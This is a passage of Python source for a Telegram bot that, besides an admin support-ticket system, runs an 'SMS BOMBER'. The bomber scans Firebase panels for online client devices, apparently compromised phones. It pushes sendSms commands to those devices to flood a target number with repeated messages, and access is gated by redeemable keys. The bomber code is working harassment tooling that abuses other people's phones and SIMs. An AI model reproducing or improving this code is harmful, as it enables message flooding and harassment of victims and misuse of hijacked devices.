            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("CANCEL", callback_data="main_home")],
            ]),
        )
        return

    if data == "admin_tickets":
        if uid not in ADMIN_IDS:
            await q.answer("Admin only.", show_alert=True)
            return
        open_t = [t for t in TICKETS if t.get("status") == "open"]
        if not open_t:
            await _safe_edit_callback_message(q, 
                "🎫 *Open Tickets*\n\nKoi open ticket nahi.",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid),
            )
            return
        rows = []
        for t in sorted(open_t, key=lambda x: int(x.get("id") or 0), reverse=True)[:30]:
            preview = (t.get("message") or "")[:28].replace("\n", " ")
            rows.append([InlineKeyboardButton(
                f"#{t.get('id')} · {t.get('user_id')} · {preview}",
                callback_data=f"ticket_view:{t.get('id')}",
            )])
        rows.append([InlineKeyboardButton("ADMIN PANEL", callback_data="admin_back")])
        await _safe_edit_callback_message(q, 
            f"🎫 *Open Tickets* ({len(open_t)})\n\nSelect to view:",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return

    if data.startswith("ticket_view:"):
        if uid not in ADMIN_IDS:
            return
        tid = int(data.split(":", 1)[1])
        t = get_ticket(tid)
        if not t:
            await q.answer("Not found.", show_alert=True)
            return
        body = (
            f"🎫 *Ticket #{t.get('id')}*\n"
            f"Status: `{t.get('status')}`\n"
            f"User: `{t.get('user_id')}` (@{(t.get('username') or '—')})\n"
            f"Time: `{t.get('created_at')}`\n\n"
            f"*Message:*\n{(t.get('message') or '')[:1500]}\n"
        )
        replies = t.get("replies") or []
        if replies:
            body += "\n*Replies:*\n"
            for r in replies[-5:]:
                body += f"• [{r.get('by')}] {r.get('text')[:200]}\n"
        await _safe_edit_callback_message(q, 
            body,
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("REPLY", callback_data=f"ticket_reply:{tid}")],
                [InlineKeyboardButton("CLOSE", callback_data=f"ticket_close:{tid}")],
                [InlineKeyboardButton("TICKETS", callback_data="admin_tickets")],
            ]),
        )
        return

    if data.startswith("ticket_reply:"):
        if uid not in ADMIN_IDS:
            return
        tid = int(data.split(":", 1)[1])
        context.user_data["admin_action"] = f"ticket_reply:{tid}"
        await _safe_edit_callback_message(q, 
            f"💬 *Reply to ticket #{tid}*\n\nReply message bhejo:",
            parse_mode="Markdown",
            reply_markup=admin_back_kb(),
        )
        return

    if data.startswith("ticket_close:"):
        if uid not in ADMIN_IDS:
            return
        tid = int(data.split(":", 1)[1])
        t = get_ticket(tid)
        if not t:
            await q.answer("Not found.", show_alert=True)
            return
        close_ticket(tid)
        try:
            await context.bot.send_message(
                chat_id=int(t.get("user_id")),
                text=f"✅ Your ticket #{tid} has been closed by admin.",
            )
        except Exception:
            pass
        await _safe_edit_callback_message(q, 
            f"✅ Ticket #{tid} closed.",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("TICKETS", callback_data="admin_tickets")],
                [InlineKeyboardButton("ADMIN", callback_data="admin_back")],
            ]),
        )
        return


async def handle_ticket_user_message(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    """If user is composing a ticket, save it. Returns True if handled."""
    if not context.user_data.get("awaiting_ticket"):
        return False
    msg = update.message
    if not msg or not msg.text:
        return False
    user = msg.from_user
    uid = user.id if user else 0
    text_body = msg.text.strip()
    if not text_body:
        await msg.reply_text("Empty message. Ticket cancel — /start")
        return True
    context.user_data.pop("awaiting_ticket", None)
    username = (user.username or user.first_name or "") if user else ""
    ticket = create_ticket(uid, username, text_body)
    notify = (
        f"🎫 <b>New Support Ticket #{ticket['id']}</b>\n"
        f"👤 User: <code>{uid}</code> (@{html_escape(username)})\n"
        f"🕒 {ticket['created_at']}\n\n"
        f"{html_escape(text_body[:1500])}"
    )
    for adm in list(ADMIN_IDS):
        try:
            await context.bot.send_message(
                chat_id=adm,
                text=notify,
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("VIEW", callback_data=f"ticket_view:{ticket['id']}")],
                    [InlineKeyboardButton("REPLY", callback_data=f"ticket_reply:{ticket['id']}")],
                ]),
            )
        except Exception as exc:
            logger.info("ticket notify failed %s: %s", adm, exc)
    await msg.reply_text(
        f"✅ Ticket <b>#{ticket['id']}</b> submitted.\n"
        "Admin reply karega jald.",
        parse_mode="HTML",
        reply_markup=plain_main_kb(uid),
    )
    return True



# ============================================================
# SMS BOMBER — admin-approved users only
# All blast logs are forwarded to every admin
# ============================================================
_bomber_lock = asyncio.Lock()
BOMBER_APPROVED: Set[int] = set()
BOMBER_SESSIONS: Dict[int, dict] = {}
BOMBER_TASKS: Dict[int, asyncio.Task] = {}
BOMBER_CACHED_DEVICES: List[dict] = []
BOMBER_LAST_SCAN: float = 0.0
BOMBER_SCANNING = False


def _load_bomber_approved() -> Set[int]:
    try:
        with open(BOMBER_APPROVED_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, list):
            return {int(x) for x in data}
        if isinstance(data, dict):
            return {int(x) for x in (data.get("approved") or [])}
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError, ValueError):
        pass
    return set()


def _save_bomber_approved():
    try:
        with open(BOMBER_APPROVED_FILE, "w", encoding="utf-8") as fh:
            json.dump(sorted(BOMBER_APPROVED), fh, indent=2)
    except OSError as exc:
        logger.warning("could not save bomber approved: %s", exc)


BOMBER_APPROVED = _load_bomber_approved()


def is_bomber_approved(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return int(user_id) in BOMBER_APPROVED


def approve_bomber(user_id: int) -> dict:
    uid = int(user_id)
    if uid in BOMBER_APPROVED:
        return {"success": False, "reason": "already"}
    BOMBER_APPROVED.add(uid)
    _save_bomber_approved()
    return {"success": True}


def revoke_bomber(user_id: int) -> dict:
    uid = int(user_id)
    if uid not in BOMBER_APPROVED:
        return {"success": False, "reason": "not_approved"}
    BOMBER_APPROVED.discard(uid)
    _save_bomber_approved()
    stop_bomber_session(uid)
    return {"success": True}


def bomber_menu_kb(user_id: int = 0):
    rows = [
        [styled_button("START BLAST", "bomber_start", icon="rocket")],
        [styled_button("STOP BLAST", "bomber_stop", icon="cross")],
        [styled_button("SCAN DEVICES", "bomber_scan", icon="search")],
        [styled_button("MY STATUS", "bomber_status", icon="chart")],
        [styled_button("REDEEM BOMBER KEY", "bomber_redeem", icon="key")],
    ]
    if user_id in ADMIN_IDS:
        rows.append([styled_button("ADD FIREBASE", "bomber_add_fb", icon="zap")])
        rows.append([styled_button("MANAGE FIREBASES", "bomber_manage_fb", icon="eyes")])
        rows.append([styled_button("GEN BOMBER KEY", "bomber_genkey", icon="key")])
        rows.append([styled_button("LIST BOMBER KEYS", "bomber_listkeys", icon="unlock")])
    rows.append([styled_button("MAIN MENU", "main_home", icon="back")])
    return InlineKeyboardMarkup(rows)


def bomber_speed_kb():
    return InlineKeyboardMarkup([
        [
            styled_button("FAST", "bomber_speed:fast", icon="zap"),
            styled_button("MEDIUM", "bomber_speed:medium", icon="online"),
            styled_button("SLOW", "bomber_speed:slow", icon="hourglass"),
        ],
        [styled_button("CANCEL", "mode_bomber", icon="cross")],
    ])


def bomber_cancel_kb():
    return InlineKeyboardMarkup([
        [styled_button("STOP BLAST", "bomber_stop", icon="cross")],
    ])


async def _bomber_notify_admins(bot, text: str, parse_mode: str = "HTML"):
    for adm in list(ADMIN_IDS):
        try:
            await bot.send_message(chat_id=adm, text=text, parse_mode=parse_mode, disable_web_page_preview=True)
        except Exception as exc:
            logger.info("bomber admin notify failed %s: %s", adm, exc)


def _mask_number(number: str) -> str:
    n = (number or "").strip()
    if len(n) <= 4:
        return n
    return n[:2] + "******" + n[-4:]


def _device_is_online_bomber(device_data: dict) -> bool:
    if not isinstance(device_data, dict):
        return False
    return any([
        device_data.get("isOnline"),
        device_data.get("online"),
        device_data.get("connected"),
        device_data.get("status") in ("online", "active", True, 1, "Online"),
    ])


async def bomber_fb_put(base_url: str, path: str, payload: dict) -> bool:
    url = base_url.rstrip("/") + path
    for attempt in range(3):
        try:
            async with httpx.AsyncClient(timeout=8.0) as client:
                r = await client.put(url, json=payload)
                if 200 <= r.status_code < 300:
                    return True
        except Exception as exc:
            logger.warning("bomber_fb_put attempt %s: %s", attempt + 1, exc)
        await asyncio.sleep(0.4 * (attempt + 1))
    return False


async def bomber_send_sms(fb_url: str, dev_id: str, sim_slot: int, to: str, message: str) -> bool:
    return await bomber_fb_put(
        fb_url,
        f"/clients/{dev_id}/webhookEvent/sendSms.json",
        {
            "from": sim_slot,
            "to": (to or "").strip(),
            "message": (message or "").strip(),
            "isSended": False,
            "timestamp": int(time.time()),
        },
    )


async def bomber_scan_devices(fb_list: List[Tuple[str, str]]) -> List[dict]:
    global BOMBER_CACHED_DEVICES, BOMBER_LAST_SCAN, BOMBER_SCANNING
    if BOMBER_SCANNING:
        return list(BOMBER_CACHED_DEVICES)
    BOMBER_SCANNING = True
    results: List[dict] = []
    try:
        if not fb_list:
            fb_list = list(bomber_fb_list)
        sem = asyncio.Semaphore(12)

        async def fetch_fb(url: str, tag: str):
            shallow = url.rstrip("/") + "/clients.json?shallow=true"
            try:
                async with httpx.AsyncClient(timeout=12.0, follow_redirects=True) as client:
                    r = await client.get(shallow)
                    if r.status_code != 200:
                        return
                    txt = (r.text or "").strip()
                    if not txt or txt == "null":
                        return
                    ids = r.json()
                    if not isinstance(ids, dict):
                        return
                    dev_ids = list(ids.keys())[:80]

                    async def one(dev_id: str):
                        async with sem:
                            try:
                                rr = await client.get(url.rstrip("/") + f"/clients/{dev_id}.json", timeout=8.0)
                                if rr.status_code != 200:
                                    return None
                                data = rr.json()
                                if not isinstance(data, dict) or not _device_is_online_bomber(data):
                                    return None
                                name = data.get("deviceName") or data.get("name") or dev_id[:16]
                                sims = data.get("sims") or data.get("sim") or []
                                if isinstance(sims, dict):
                                    sims = list(sims.values())
                                return {
                                    "fb_url": url,
                                    "fb_tag": tag,
                                    "dev_id": dev_id,
                                    "dev_name": str(name)[:32],
                                    "sims": sims if isinstance(sims, list) else [],
                                    "raw": data,
                                }
                            except Exception:
                                return None

                    batch = await asyncio.gather(*[one(d) for d in dev_ids])
                    for item in batch:
                        if item:
                            results.append(item)
            except Exception as exc:
                logger.warning("bomber scan fb %s: %s", tag, exc)

        await asyncio.gather(*[fetch_fb(u, t) for u, t in fb_list])
        BOMBER_CACHED_DEVICES = results
        BOMBER_LAST_SCAN = time.time()
    finally:
        BOMBER_SCANNING = False
    return results


def stop_bomber_session(uid: int):
    sess = BOMBER_SESSIONS.get(uid)
    if sess:
        sess["cancelled"] = True
    task = BOMBER_TASKS.pop(uid, None)
    if task and not task.done():
        task.cancel()
    BOMBER_SESSIONS.pop(uid, None)


async def _bomber_progress_bar(sent: int, failed: int, total: int) -> str:
    width = 16
    done = min(width, int(width * (sent + failed) / max(1, total)))
    bar = "█" * done + "░" * (width - done)
    pct = int(100 * (sent + failed) / max(1, total))
    return f"{bar} {pct}%"


async def run_bomber_blast(bot, uid: int, chat_id: int, number: str, message: str,
                           count: int, speed: float, devices: List[dict]):
    sess = {
        "cancelled": False,
        "sent": 0,
        "failed": 0,
        "number": number,
        "message": message,
        "count": count,
        "speed": speed,
        "start": time.time(),
    }
    BOMBER_SESSIONS[uid] = sess
    speed_label = {
        BOMBER_SEND_DELAY_FAST: "FAST",
        BOMBER_SEND_DELAY_MEDIUM: "MEDIUM",
        BOMBER_SEND_DELAY_SLOW: "SLOW",
    }.get(speed, "CUSTOM")

    await _bomber_notify_admins(
        bot,
        f"{pe('alert')} <b>BOMBER STARTED</b>\n"
        f"👤 User: <code>{uid}</code>\n"
        f"📱 Target: <code>{html_escape(number)}</code>\n"
        f"🔢 Count: <code>{count}</code>\n"
        f"⚡ Speed: <b>{speed_label}</b>\n"
        f"📡 Devices: <code>{len(devices)}</code>\n"
        f"📝 Msg: <code>{html_escape((message or '')[:120])}</code>\n"
        f"<b>VIP ALL IN ONE · BOMBER</b>",
    )

    progress_msg = None
    try:
        progress_msg = await bot.send_message(
            chat_id=chat_id,
            text=(
                f"{pe('rocket')} <b>BLAST RUNNING</b>\n"
                f"📱 <code>{html_escape(str(number))}</code>\n"
                f"{await _bomber_progress_bar(0, 0, count)}\n"
                f"{pe('check')} Sent: <b>0</b> · {pe('cross')} Failed: <b>0</b>\n"
                f"⚡ {speed_label} · Devices: {len(devices)}"
            ),
            parse_mode="HTML",
            reply_markup=bomber_cancel_kb(),
        )
    except Exception:
        pass

    last_edit = 0.0
    dev_idx = 0
    usable = [d for d in devices if d.get("dev_id")]
    if not usable:
        stop_bomber_session(uid)
        try:
            await bot.send_message(
                chat_id,
                f"{pe('warn')} No online devices. Scan first.",
                parse_mode="HTML",
                reply_markup=bomber_menu_kb(uid),
            )
        except Exception:
            pass
        await _bomber_notify_admins(bot, f"{pe('warn')} Bomber uid={uid} aborted — zero devices.")
        return

    for i in range(count):
        if sess.get("cancelled"):
            break
        dev = usable[dev_idx % len(usable)]
        dev_idx += 1
        sim_slot = 0
        sims = dev.get("sims") or []
        if isinstance(sims, list) and sims:
            try:
                entry = sims[i % len(sims)]
                sim_slot = int(entry.get("slot", 0)) if isinstance(entry, dict) else 0
            except Exception:
                sim_slot = 0
        ok = await bomber_send_sms(dev["fb_url"], dev["dev_id"], sim_slot, number, message)
        if ok:
            sess["sent"] += 1
        else:
            sess["failed"] += 1

        now = time.time()
        if progress_msg and (now - last_edit) >= BOMBER_PROGRESS_INTERVAL:
            last_edit = now
            try:
                await bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=progress_msg.message_id,
                    text=(
                        f"{pe('rocket')} <b>BLAST RUNNING</b>\n"
                        f"📱 <code>{html_escape(str(number))}</code>\n"
                        f"{await _bomber_progress_bar(sess['sent'], sess['failed'], count)}\n"
                        f"{pe('check')} Sent: <b>{sess['sent']}</b> · {pe('cross')} Failed: <b>{sess['failed']}</b>\n"
                        f"⚡ {speed_label} · Devices: {len(usable)}"
                    ),
                    parse_mode="HTML",
                    reply_markup=bomber_cancel_kb(),
                )
            except Exception:
                pass
        await asyncio.sleep(speed)

    duration = int(time.time() - sess["start"])
    status = "STOPPED" if sess.get("cancelled") else "FINISHED"
    summary = (
        f"{pe('tada') if status == 'FINISHED' else pe('warn')} <b>BOMBER {status}</b>\n"
        f"👤 User: <code>{uid}</code>\n"
        f"📱 Target: <code>{html_escape(str(number))}</code>\n"
        f"{pe('check')} Sent: <b>{sess['sent']}</b>\n"
        f"{pe('cross')} Failed: <b>{sess['failed']}</b>\n"
        f"⏱ Duration: <b>{duration}s</b>\n"
        f"<b>VIP ALL IN ONE · BOMBER</b>"
    )
    await _bomber_notify_admins(bot, summary)
    try:
        if progress_msg:
            await bot.edit_message_text(
                chat_id=chat_id,
                message_id=progress_msg.message_id,
                text=summary,
                parse_mode="HTML",
                reply_markup=bomber_menu_kb(uid),
            )
        else:
            await bot.send_message(chat_id, summary, parse_mode="HTML", reply_markup=bomber_menu_kb(uid))
    except Exception:
        try:
            await bot.send_message(chat_id, summary, parse_mode="HTML", reply_markup=bomber_menu_kb(uid))
        except Exception:
            pass
    BOMBER_SESSIONS.pop(uid, None)
    BOMBER_TASKS.pop(uid, None)


async def bomber_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    data = q.data or ""
    uid = q.from_user.id
    chat_id = q.message.chat_id if q.message else uid

    if is_banned(uid) and uid not in ADMIN_IDS:
        await _safe_edit_callback_message(q, "🚫 You are banned.", reply_markup=main_home_kb(uid))
        return

    if data == "admin_bomber_approve":
        if uid not in ADMIN_IDS:
            return
        context.user_data["admin_action"] = "bomber_approve"
        await _safe_edit_callback_message(q, 
            f"{pe('rocket')} <b>Approve Bomber Access</b>\n\n"
            "User ID bhejo jisko SMS Bomber allow karna hai.\n"
            "Example: <code>123456789</code>",
            parse_mode="HTML",
            reply_markup=admin_back_kb(),
        )
        return

    if data == "admin_bomber_revoke":
        if uid not in ADMIN_IDS:
            return
        context.user_data["admin_action"] = "bomber_revoke"
        approved = sorted(BOMBER_APPROVED)
        lines = [f"{pe('cross')} <b>Revoke Bomber Access</b>\n"]
        if approved:
            lines.append("Approved users:")
            for a in approved[:40]:
                lines.append(f"• <code>{a}</code>")
            lines.append("\nUser ID bhejo to revoke.")
        else:
            lines.append("Koi approved user nahi.")
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=admin_back_kb(),
        )
        return

    if data == "admin_bomber_list":
        if uid not in ADMIN_IDS:
            return
        approved = sorted(BOMBER_APPROVED)
        lines = [f"{pe('rocket')} <b>Bomber Approved</b> ({len(approved)})\n"]
        if not approved:
            lines.append("\nEmpty list.")
        else:
            for a in approved[:50]:
                active = "🟢" if a in BOMBER_SESSIONS else "⚪"
                lines.append(f"{active} <code>{a}</code>")
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=admin_panel_kb(uid),
        )
        return

    if data == "mode_bomber":
        set_mode(uid, "bomber")
        if not is_bomber_approved(uid):
            await _safe_edit_callback_message(q, 
                (
                    f"{pe('rocket')} <b>SMS BOMBER</b> {pe('fire')}\n\n"
                    f"{pe('lock')} <b>Access required</b>\n\n"
                    f"Admin key se access lo, ya admin se approve karwao.\n\n"
                    f"{pe('shield')} <b>VIP ALL IN ONE</b>"
                ),
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([
                    [styled_button("REDEEM BOMBER KEY", "bomber_redeem", icon="key")],
                    [styled_button("MAIN MENU", "main_home", icon="back")],
                ]),
            )
            return
        # auto background online device scan (non-blocking)
        async def _bg_scan():
            try:
                await bomber_scan_devices(list(bomber_fb_list))
            except Exception as exc:
                logger.warning("bomber bg scan: %s", exc)
        if not BOMBER_SCANNING:
            asyncio.create_task(_bg_scan())
        online = len(BOMBER_CACHED_DEVICES)
        age = int(time.time() - BOMBER_LAST_SCAN) if BOMBER_LAST_SCAN else -1
        age_txt = f"{age}s ago" if age >= 0 else "scanning…"
        await _safe_edit_callback_message(q,
            f"┏━━━━━━━━━━━━━━━━━━━━━━┓\n"
            f"   <b>SMS BOMBER</b>\n"
            f"   <i>auto scan running</i>\n"
            f"┗━━━━━━━━━━━━━━━━━━━━━━┛\n\n"
            f"✓ Access approved\n"
            f"● Online devices cached: <code>{online}</code> ({age_txt})\n"
            f"◆ Background scan starts on open\n"
            f"◆ START BLAST uses online numbers only\n\n"
            f"<i>scan finishes in background — start jab ready</i>",
            parse_mode="HTML",
            reply_markup=bomber_menu_kb(uid),
        )
        return

    if data == "bomber_redeem":
        context.user_data["bomber_flow"] = "redeem_key"
        await _safe_edit_callback_message(q, 
            f"{pe('key')} <b>Redeem Bomber Key</b>\n\n"
            f"Apna bomber access key bhejo.\n"
            f"Example: <code>BMB-XXXX-XXXX-XXXX</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("CANCEL", callback_data="mode_bomber")],
            ]),
        )
        return

    if data in ("admin_bomber_genkey", "bomber_genkey"):
        if uid not in ADMIN_IDS:
            await q.answer("Admin only.", show_alert=True)
            return
        context.user_data["admin_action"] = "bomber_genkey"
        await _safe_edit_callback_message(q, 
            f"{pe('key')} <b>Generate Bomber Key</b> (Admin)\n\n"
            f"Max uses bhejo.\nExample: <code>1</code> or <code>5 promo</code>",
            parse_mode="HTML",
            reply_markup=admin_back_kb(),
        )
        return

    if data in ("admin_bomber_listkeys", "bomber_listkeys"):
        if uid not in ADMIN_IDS:
            await q.answer("Admin only.", show_alert=True)
            return
        keys = list_bomber_keys(25)
        if not keys:
            text = f"{pe('key')} <b>Bomber Keys</b>\n\nNo keys yet."
        else:
            lines = [f"{pe('key')} <b>Bomber Keys</b> ({len(keys)})\n"]
            for k in keys:
                st = "🟢" if k.get("active") else "🔴"
                lines.append(
                    f"{st} <code>{k['code']}</code> — {k['used']}/{k['max_uses']}"
                )
            text = "\n".join(lines)
        back = admin_panel_kb(uid) if data.startswith("admin_") else bomber_menu_kb(uid)
        await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=back)
        return

    if data == "bomber_add_fb":
        if uid not in ADMIN_IDS:
            await q.answer("Admin only.", show_alert=True)
            return
        if len(bomber_fb_list) >= MAX_BOMBER_FIREBASES:
            await q.answer(f"Max {MAX_BOMBER_FIREBASES} Bomber Firebase allowed.", show_alert=True)
            return
        context.user_data["admin_action"] = "bomber_add_fb"
        await _safe_edit_callback_message(q, 
            f"{pe('zap')} <b>Bomber · Add Firebase</b> (Admin)\n\n"
            f"Single URL, bulk text, ya <code>.txt</code> file bhejo.\n\n"
            f"<i>Bomber FB list (alag from OTP)</i>\n"
            f"Panels: <code>{len(bomber_fb_list)}</code>/{MAX_BOMBER_FIREBASES}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("BOMBER", callback_data="mode_bomber")],
            ]),
        )
        return

    if data == "bomber_manage_fb":
        if uid not in ADMIN_IDS:
            await q.answer("Admin only.", show_alert=True)
            return
        if not bomber_fb_list:
            await _safe_edit_callback_message(q, 
                f"{pe('warn')} No Bomber Firebase configured.\nUse ADD FIREBASE.",
                parse_mode="HTML",
                reply_markup=bomber_menu_kb(uid),
            )
            return
        lines = [
            f"{pe('eyes')} <b>Bomber Firebases</b> ({len(bomber_fb_list)}/{MAX_BOMBER_FIREBASES})\n"
        ]
        for i, (url, tag) in enumerate(bomber_fb_list[:30], 1):
            lines.append(f"{i}. <code>{tag}</code> — <code>{html_escape(url[:50])}</code>")
        if len(bomber_fb_list) > 30:
            lines.append(f"... +{len(bomber_fb_list)-30} more")
        lines.append(f"\n{pe('pin')} OTP Dashboard uses a separate Firebase list")
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=bomber_menu_kb(uid),
        )
        return

    if not is_bomber_approved(uid):
        await _safe_edit_callback_message(q, 
            f"{pe('lock')} Bomber access nahi hai.",
            parse_mode="HTML",
            reply_markup=main_home_kb(uid),
        )
        return

    if data == "bomber_status":
        sess = BOMBER_SESSIONS.get(uid)
        if sess and not sess.get("cancelled"):
            text = (
                f"{pe('chart')} <b>BLAST ACTIVE</b>\n"
                f"📱 <code>{html_escape(_mask_number(sess.get('number','')))}</code>\n"
                f"{pe('check')} Sent: <b>{sess.get('sent',0)}</b>\n"
                f"{pe('cross')} Failed: <b>{sess.get('failed',0)}</b>\n"
                f"🎯 Target total: <b>{sess.get('count',0)}</b>"
            )
        else:
            text = (
                f"{pe('chart')} <b>BOMBER STATUS</b>\n\n"
                f"No active blast.\n"
                f"Devices cached: <code>{len(BOMBER_CACHED_DEVICES)}</code>"
            )
        await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=bomber_menu_kb(uid))
        return

    if data == "bomber_scan":
        await _safe_edit_callback_message(q, f"{pe('search')} Scanning online devices...", parse_mode="HTML")
        fb_list = list(bomber_fb_list)
        devices = await bomber_scan_devices(fb_list)
        await _bomber_notify_admins(
            context.bot,
            f"{pe('search')} <b>BOMBER SCAN</b>\n"
            f"👤 User: <code>{uid}</code>\n"
            f"📡 Online devices: <b>{len(devices)}</b>\n"
            f"🔗 Firebases: <code>{len(fb_list)}</code>\n"
            f"<b>VIP ALL IN ONE · BOMBER</b>",
        )
        lines = [
            f"{pe('check')} <b>Scan complete</b>\n",
            f"📡 Online devices: <b>{len(devices)}</b>\n",
        ]
        for i, d in enumerate(devices[:15], 1):
            lines.append(f"{i}. <code>{html_escape(d.get('dev_name','?'))}</code> · {d.get('fb_tag','FB')}")
        if len(devices) > 15:
            lines.append(f"\n... +{len(devices)-15} more")
        await _safe_edit_callback_message(q, 
            "\n".join(lines) + f"\n\n{pe('shield')} <b>VIP ALL IN ONE</b>",
            parse_mode="HTML",
            reply_markup=bomber_menu_kb(uid),
        )
        return

    if data == "bomber_stop":
        was = uid in BOMBER_SESSIONS
        stop_bomber_session(uid)
        await _bomber_notify_admins(
            context.bot,
            f"{pe('cross')} <b>BOMBER STOPPED</b>\n👤 User: <code>{uid}</code>\n"
            f"{'Session cancelled.' if was else 'No active session.'}\n"
            f"<b>VIP ALL IN ONE · BOMBER</b>",
        )
        await _safe_edit_callback_message(q, 
            f"{pe('cross')} <b>Blast stopped.</b>" if was else f"{pe('warn')} No active blast.",
            parse_mode="HTML",
            reply_markup=bomber_menu_kb(uid),
        )
        return

    if data == "bomber_start":
        if uid in BOMBER_SESSIONS and not BOMBER_SESSIONS[uid].get("cancelled"):
            await q.answer("Blast already running. Stop first.", show_alert=True)
            return
        context.user_data["bomber_flow"] = "number"
        context.user_data.pop("bomber_number", None)
        context.user_data.pop("bomber_message", None)
        context.user_data.pop("bomber_count", None)
        await _safe_edit_callback_message(q, 
            f"{pe('rocket')} <b>START BLAST</b>\n\n"
            f"Target number bhejo (with country code):\n"
            f"<i>Example: 919876543210</i>\n\n"
            f"Cancel: /start",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("CANCEL", callback_data="mode_bomber")],
            ]),
        )
        return

    if data.startswith("bomber_speed:"):
        speed_key = data.split(":", 1)[1]
        speed_map = {
            "fast": BOMBER_SEND_DELAY_FAST,
            "medium": BOMBER_SEND_DELAY_MEDIUM,
            "slow": BOMBER_SEND_DELAY_SLOW,
        }
        speed = speed_map.get(speed_key, BOMBER_DEFAULT_SPEED)
        number = context.user_data.get("bomber_number")
        message = context.user_data.get("bomber_message")
        count = int(context.user_data.get("bomber_count") or 0)
        if not number or not message or count < 1:
            await _safe_edit_callback_message(q, 
                f"{pe('warn')} Session incomplete. Start again.",
                parse_mode="HTML",
                reply_markup=bomber_menu_kb(uid),
            )
            return
        devices = list(BOMBER_CACHED_DEVICES)
        if not devices:
            fb_list = list(bomber_fb_list)
            devices = await bomber_scan_devices(fb_list)
        if not devices:
            await _safe_edit_callback_message(q, 
                f"{pe('warn')} No online devices found. Add Firebase / wait for devices.",
                parse_mode="HTML",
                reply_markup=bomber_menu_kb(uid),
            )
            return
        for k in ("bomber_flow", "bomber_number", "bomber_message", "bomber_count"):
            context.user_data.pop(k, None)
        await _safe_edit_callback_message(q, 
            f"{pe('rocket')} Launching blast on <b>{len(devices)}</b> device(s)...",
            parse_mode="HTML",
        )
        task = asyncio.create_task(
            run_bomber_blast(context.bot, uid, chat_id, number, message, count, speed, devices)
        )
        BOMBER_TASKS[uid] = task
        return


async def handle_bomber_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    flow = context.user_data.get("bomber_flow")
    if not flow:
        return False
    msg = update.message
    if not msg or not msg.text:
        return False
    uid = msg.from_user.id if msg.from_user else 0
    text = msg.text.strip()

    if flow == "redeem_key":
        context.user_data.pop("bomber_flow", None)
        result = await redeem_bomber_key(uid, text)
        if not result.get("success"):
            reason = result.get("reason")
            err = {
                "invalid": f"{pe('cross')} Invalid bomber key.",
                "disabled": f"{pe('cross')} Key disabled / exhausted.",
                "already_used": f"{pe('warn')} Ye key aap pehle use kar chuke ho.",
                "limit_reached": f"{pe('cross')} Key limit reach ho chuki hai.",
            }.get(reason, f"{pe('cross')} Redeem failed.")
            await msg.reply_text(err, parse_mode="HTML", reply_markup=bomber_menu_kb(uid))
            return True
        await msg.reply_text(
            f"{pe('tada')} <b>Bomber Access Unlocked!</b>\n\n"
            f"{pe('check')} Key claim successful.\n"
            f"Slots left: <b>{result.get('remaining_slots', 0)}</b>\n\n"
            f"Ab <b>START BLAST</b> use kar sakte ho.",
            parse_mode="HTML",
            reply_markup=bomber_menu_kb(uid),
        )
        try:
            await _bomber_notify_admins(
                context.bot,
                f"{pe('key')} <b>BOMBER KEY REDEEMED</b>\n"
                f"👤 User: <code>{uid}</code>\n"
                f"🔑 <code>{html_escape(text.strip().upper())}</code>\n"
                f"<b>VIP ALL IN ONE · BOMBER</b>",
            )
        except Exception:
            pass
        return True

    if not is_bomber_approved(uid):
        context.user_data.pop("bomber_flow", None)
        return False

    if flow == "number":
        digits = re.sub(r"[^\d+]", "", text)
        if len(re.sub(r"\D", "", digits)) < 8:
            await msg.reply_text(
                f"{pe('cross')} Valid number bhejo (min 8 digits).",
                parse_mode="HTML",
            )
            return True
        context.user_data["bomber_number"] = digits
        context.user_data["bomber_flow"] = "message"
        await msg.reply_text(
            f"{pe('mail')} <b>Message</b>\n\n"
            f"Target: <code>{html_escape(_mask_number(digits))}</code>\n"
            f"Ab SMS text bhejo:",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("CANCEL", callback_data="mode_bomber")],
            ]),
        )
        return True

    if flow == "message":
        if len(text) < 1:
            await msg.reply_text(f"{pe('cross')} Empty message.", parse_mode="HTML")
            return True
        context.user_data["bomber_message"] = text[:500]
        context.user_data["bomber_flow"] = "count"
        await msg.reply_text(
            f"{pe('chart')} <b>Count</b>\n\n"
            f"Kitni SMS bhejni hain? (1–{BOMBER_MAX_COUNT})",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("CANCEL", callback_data="mode_bomber")],
            ]),
        )
        return True

    if flow == "count":
        try:
            count = int(re.sub(r"\D", "", text) or "0")
        except ValueError:
            count = 0
        if count < 1 or count > BOMBER_MAX_COUNT:
            await msg.reply_text(
                f"{pe('cross')} 1 se {BOMBER_MAX_COUNT} ke beech number bhejo.",
                parse_mode="HTML",
            )
            return True
        context.user_data["bomber_count"] = count
        context.user_data["bomber_flow"] = "speed"
        await msg.reply_text(
            f"{pe('zap')} <b>Speed select karo</b>\n\n"
            f"📱 {_mask_number(context.user_data.get('bomber_number',''))}\n"
            f"🔢 Count: <b>{count}</b>",
            parse_mode="HTML",
